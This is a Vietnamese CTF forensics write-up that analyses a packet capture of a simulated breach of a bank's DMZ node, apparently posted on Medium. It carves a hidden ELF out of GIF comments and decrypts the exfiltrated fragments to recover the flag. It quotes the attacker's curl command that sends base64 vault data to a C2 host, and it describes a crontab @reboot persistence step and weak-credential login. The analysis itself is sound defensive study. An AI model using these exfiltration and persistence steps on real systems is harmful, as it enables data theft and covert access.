# WRITE UP FOR2-VCS CTF BLUE

> Challenge: **Egress windows** — For02 (500, Hard, Content)

Hello mọi người, nay mình sẽ viết write-up cho bài for2 nhé.

& Đề bài:

![Đề bài For02 — Challenge: Egress windows](medium_images/image-01.png)

& Phân tích:

Thông tin file:

![Wireshark — Capture File Properties của attack.pcap](medium_images/image-02.png)

Đầu tiên mình sẽ đi xem thử xem có những cặp IP và port nào connect với nhau, sau đó đi xem danh sách HTTP request theo HOST nhé:

![Wireshark — Conversations → IPv4](medium_images/image-03.png)

![Wireshark — HTTP Requests theo HOST (phần 1)](medium_images/image-04.png)

![Wireshark — HTTP Requests theo HOST (phần 2)](medium_images/image-05.png)

Qua trên có thể phân tích trước rằng:

- IP `172.28.0.20` là node của DMZ `vietinbank-dmz-01` (do nó gọi đến các IP phía dưới đây)
- IP `172.28.0.30` là collector
- IP `172.28.0.40` là vault
- IP `172.28.0.50` là backup
- IP `172.28.0.60` là core

Còn IP `172.28.0.10` giờ ta sẽ đi xem thử nó có chức năng gì bằng cách sài filter để lọc ra nó nhé:

```text
ip.addr == 172.28.0.10 && http
```

![Wireshark — lọc ip.addr == 172.28.0.10 && http](medium_images/image-06.png)

Vừa vào ta đã thấy nó có sử dụng nmap trong này rồi, vậy là attacker đã dùng công cụ trên để scan vào trong hạ tầng của ip `.20`.

Mình thử follow theo HTTP thì thấy cái này:

![Wireshark — Follow HTTP Stream tới 172.28.0.10:8000](medium_images/image-07.png)

Đây là một HTTP request mã hóa bằng base64 với nơi mà attacker để C2 của mình host là `…10:8000` và user-agent là `curl/7.81.0`.

Lọc request ở ảnh HTTP request theo HOST mình để ở trên thì có duy nhất `/api/v1/push?seq`, mình để ý thấy có 2 lần xuất hiện `seq=0`, có ám chỉ dữ liệu bị chia theo cửa sổ egress giống như ở đề bài nên đây có thể là phần mảnh quan trọng.

Do cổng `.10` kết nối với cổng `20.22` rất nhiều lần:

![Wireshark — Conversations → TCP, các kết nối tới port 22 của 172.28.0.20](medium_images/image-08.png)

nên mình đã lọc cổng 22 riêng ra, sau đó đọc TCP follow của IP `.20` cổng 22:

- Với Port A `40914`

![Follow TCP Stream — phiên SSH ghi token /tmp/.sync-nb](medium_images/image-09.png)

Đây là phiên SSH ghi token thôi.

- Với Port A `58296`

![Follow TCP Stream — phiên SSH đọc vault và exfil qua /api/v1/relay](medium_images/image-10.png)

Ta có thể thấy là đầu tiên attacker đăng nhập thành công bằng tài khoản/mật khẩu là `vietadmin/letmein123`, sau đó đọc token vault từ `/tmp/.vault-token`. Tiếp đến họ khai báo địa chỉ vault và curl để tải `index`, `ledger-2026-11.bin`, `ledger-2026-12.bin` với header `X-Vault-Token`. Rồi họ lấy mỗi byte thứ 3 của file ledger, ghi ra `relay.out`, base64 thành `relay.b64`. Sau đó attacker gửi sang C2 `http://172.28.0.10:8000/api/v1/relay?d=$(cat /tmp/sync/relay.b64)`. Kết quả sau khi gửi là `relay_http=200`, `relay_reqbytes=11019`, `24576 /tmp/sync/ledger-2026-11.bin`, `24576 /tmp/sync/ledger-2026-12.bin`, `8192 /tmp/sync/relay.out`, `57344 total`. Tức là ip `.40` là vault, còn `.10:8000` là C2 nhận dữ liệu exfil qua `/api/v1/relay`.

- Với Port A `40900`

![Follow TCP Stream — kiểm tra helper sau khi cài](medium_images/image-11.png)

Ở đây chỉ kiểm tra helper sau khi cài thôi. (*)

- Với Port A `40878`

![Follow TCP Stream — tải asset-8842.bin và brand-icon-16.gif](medium_images/image-12.png)

Ở đây chỉ tải mỗi asset file về thôi.

- Với Port A `40890`

![Follow TCP Stream — chạy asset-probe để tách bundle và cài helper](medium_images/image-13.png)

Có thể thấy `asset-probe` nhận 4 tham số đó là `<asset-8842.bin> <mid.bin> <asset.rev> <installed>`. Nó tách bundle ra file trung gian, đảo ngược thành `/tmp/asset.rev`, rồi cài thành `/opt/.sync-helper`.

- Với Port A `58272`

![Follow TCP Stream — thêm @reboot vào crontab](medium_images/image-14.png)

Ở đây đầu tiên nó in crontab hiện tại, nếu chưa có thì bỏ qua lỗi. Sau đó thêm dòng chạy `/opt/.sync-helper` mỗi khi node khởi động. Rồi ghi lại crontab và in lại để kiểm tra. Và kết quả là mỗi lần node DMZ reboot, helper sẽ tự chạy lại.

- Với Port A `34576`

![Follow TCP Stream — in /tmp/.sync-state](medium_images/image-15.png)

Đây là bảng chọn mảnh, quy tắc là:

- `s0..s9` là 10 mảnh thật.
- `n` là độ dài mỗi mảnh.
- `ct0` là 2 byte đầu của ciphertext.
- `env=14` là cờ môi trường.
- `td=f854b5c6` là digest `.text` sau khi giải mã.

Có thể tóm tắt chain tấn công như sau:

Đầu tiên kẻ tấn công dò mật khẩu, vào được bằng `vietadmin/letmein123` với quyền root. Sau đó chúng tải `asset-8842.bin` và `asset-probe`, chạy probe để tạo `/opt/.sync-helper`. Rồi họ ghi token `VNB2611T` vào `/tmp/.sync-nb`. Rồi họ cài `@reboot` vào crontab và lấy dữ liệu từ vault, backup và core, đẩy ra ngoài qua `/relay`, `/ingest` và DNS. Cuối cùng chúng in `/tmp/.sync-state`, là chìa khóa để chọn đúng mảnh dữ liệu.

Tiếp đến mình sẽ lấy helper từ file `.bin` nhé.

Trong Wireshark lọc:

```text
http.request.uri contains "asset-8842.bin"
```

![Wireshark — lọc request tải asset-8842.bin](medium_images/image-16.png)

Mình export object ra bằng:

```text
File -> Export Objects -> HTTP
```

chọn `asset-8842.bin`, lưu cùng thư mục với `attack.pcap`.

Mở file bằng hex editor. File là GIF 2 frame, nhưng phần đáng ngờ nằm ở hai comment extension tại:

```text
offset 15647
offset 671974
```

Mình nhảy tới hai offset này sẽ thấy header `21 FE`, sau đó là các sub-block. Mỗi sub-block có độ dài 1 byte ở đầu rồi tới dữ liệu.

![xxd tại offset 15647 và 671974 của asset-8842.bin](medium_images/image-17.png)

Lúc đầu mình ghép hết các sub-block rồi đảo ngược thì được file có magic ELF nhưng entry point và section header nhìn như rác. In từng block ra thì thấy cứ block index `7, 15, 23, …`, tức `i % 8 == 7`, là text commentary:

```text
brand-ops: bundle written by brand-tools 4.1;
segments are emitted at full sub-block length,
commentary is not part of the bundle
```

`commentary is not part of the bundle` nghĩa là mấy block đó không thuộc payload. Vậy nên mình bỏ các block `i % 8 == 7` (index được tính lại từ đầu cho từng comment extension), ghép các block còn lại theo đúng thứ tự rồi đảo ngược toàn bộ byte.

Code tách helper:

```python
import hashlib


def extract_helper(gif):
    pos = 6
    packed = gif[pos + 4]
    pos += 7

    if packed & 0x80:
        pos += 3 * (2 << (packed & 7))

    payload = bytearray()

    while pos < len(gif):
        b = gif[pos]

        if b == 0x3B:
            break

        if b == 0x21:
            label = gif[pos + 1]
            pos += 2
            blocks = []

            while True:
                ln = gif[pos]
                pos += 1
                if ln == 0:
                    break
                blocks.append(gif[pos:pos + ln])
                pos += ln

            if label == 0xFE:
                for i, blk in enumerate(blocks):
                    if i % 8 == 7:
                        continue
                    payload.extend(blk)

        elif b == 0x2C:
            pos += 1
            packed = gif[pos + 8]
            pos += 9

            if packed & 0x80:
                pos += 3 * (2 << (packed & 7))

            pos += 1

            while True:
                ln = gif[pos]
                pos += 1
                if ln == 0:
                    break
                pos += ln

        else:
            raise ValueError((pos, b))

    return bytes(payload)[::-1]


gif = open("asset-8842.bin", "rb").read()
helper = extract_helper(gif)
open("helper_clean.elf", "wb").write(helper)

print("size =", len(helper))
print("magic =", helper[:4])
print("sha256 =", hashlib.sha256(helper).hexdigest())
```

Output:

![Chạy code tách helper — size, magic, sha256](medium_images/image-18.png)

Kiểm tra hash:

```bash
sha256sum helper_clean.elf
```

Ra:

```text
1b393f25e90828e80c728532aad7659ce7f28c71308fa4bfdc979d4f0f630c28
```

Hash này khớp với dòng `sha256sum /opt/.sync-helper` trên nạn nhân in ra trong phiên SSH.

Tiếp theo mình đưa `helper_clean.elf` vào IDA:

Disassemble tại entry `0x511d18` thấy một stub tự giải mã vùng `.text`:

![IDA — hàm start() tại entry 0x511d18 tự giải mã .text](medium_images/image-19.png)

Thuật toán:

```text
state = 0x6E0E77A1

for i in range(0xD2030):
    state = state * 0x41C64E6D + 0x3039
    plain[i] = enc[i] ^ key[i % 16] ^ ((state >> 16) & 0xFF)
```

Key 16 byte nằm tại `0x511D84`:

![IDA — 16 byte key tại 0x511D84](medium_images/image-20.png)

```text
3f9a71c2e8045b6da173092fbc568e14
```

Sau khi giải mã xong, digest của `.text` là:

```text
0xf854b5c6
```

Con số này khớp với dòng `td=f854b5c6` trong `/tmp/.sync-state` mà attacker in ra ở phiên SSH.

Trong helper có 7 chuỗi cấu hình bị XOR bằng khóa 16 byte lặp lại. Một trong số đó là ciphertext dài 26 byte tại:

```text
0x4D30EE
```

Trong pcap có request:

```text
/api/v1/checkin?t=LW8ZpA==
```

Vì key chỉ dài 16 byte và lặp lại, lấy 16 byte đầu của ciphertext XOR với 16 byte đầu của plaintext sẽ ra khóa:

```python
d = open("helper_clean.elf", "rb").read()
ct = d[0x4D30EE - 0x400000 : 0x4D30EE - 0x400000 + 16]
pt = b"/api/v1/checkin?"
K = bytes(a ^ b for a, b in zip(ct, pt))
print("K =", K.hex())
```

Output:

```text
K = b18d4ce7f0a29356db71e408c2af6913
```

Vậy để lấy flag với thuật toán ở trên ta cần key và 10 mảnh ở `/api/v1/push?seq` ở trên, và vì `/api/v1/push?seq=0&d=F+Lcevc=` decode ra `17 e2 dc 7a f7` không có trong `.sync-state` nên nó chỉ là decoy, ta bỏ qua và lấy 10 mảnh sau nó để giải mã. Mình so độ dài `n` và hai byte đầu `ct0` trong `.sync-state` được 26 byte: `cb3608 8bc86d dd7541 3bdeb1 7290b8 0fdffc 9207 c974 820a a992`.

Đủ yếu tố rồi thì mình viết file solve thôi:

```python
import struct

MASK = 0xFFFFFFFF


def step(w):
    return (w * 0x41C64E6D + 0x3039) & MASK


K = bytes.fromhex("b18d4ce7f0a29356db71e408c2af6913")

# Tạo S-box
x = struct.unpack("<I", K[:4])[0]
seed = struct.unpack(">I", struct.pack("<I", x ^ 0xB979379E))[0]

S = list(range(256))
w = seed

for i in range(255, 0, -1):
    w = step(w)
    j = w % (i + 1)
    S[i], S[j] = S[j], S[i]

cts = {
    0: bytes.fromhex("cb3608"),
    1: bytes.fromhex("8bc86d"),
    2: bytes.fromhex("dd7541"),
    3: bytes.fromhex("3bdeb1"),
    4: bytes.fromhex("7290b8"),
    5: bytes.fromhex("0fdffc"),
    6: bytes.fromhex("9207"),
    7: bytes.fromhex("c974"),
    8: bytes.fromhex("820a"),
    9: bytes.fromhex("a992"),
}

w = struct.unpack(">I", K[:4])[0]

out = {}

for j in sorted(cts):
    w = step(w) ^ ((j * 0x9E3779B1) & MASK)
    pt = bytearray()

    for c in cts[j]:
        w = step(w)
        p = c ^ S[(w >> 16) & 0xFF]
        pt.append(p)
        w = ((p * 0x9E3779B1 + 0x85EBCA6B) & MASK) ^ w

    out[j] = bytes(pt)

for j in sorted(out):
    print(f"seq={j}: {out[j]!r}")

flag = b"".join(out[j] for j in sorted(out)).decode()
print("FLAG:", flag)
```

Output:

![Chạy solve.py — plaintext từng mảnh và FLAG](medium_images/image-21.png)

Vậy flag bài này là `VCS{m0r3_h0m4n_7h4n_h0m4n}`.

Cảm ơn mọi người đã đọc bài post của mình ạ!

---

*Bài gốc trên Medium: <https://medium.com/@melontran051207/write-up-for2-vcs-ctf-blue-d7a0cec5d63b>*
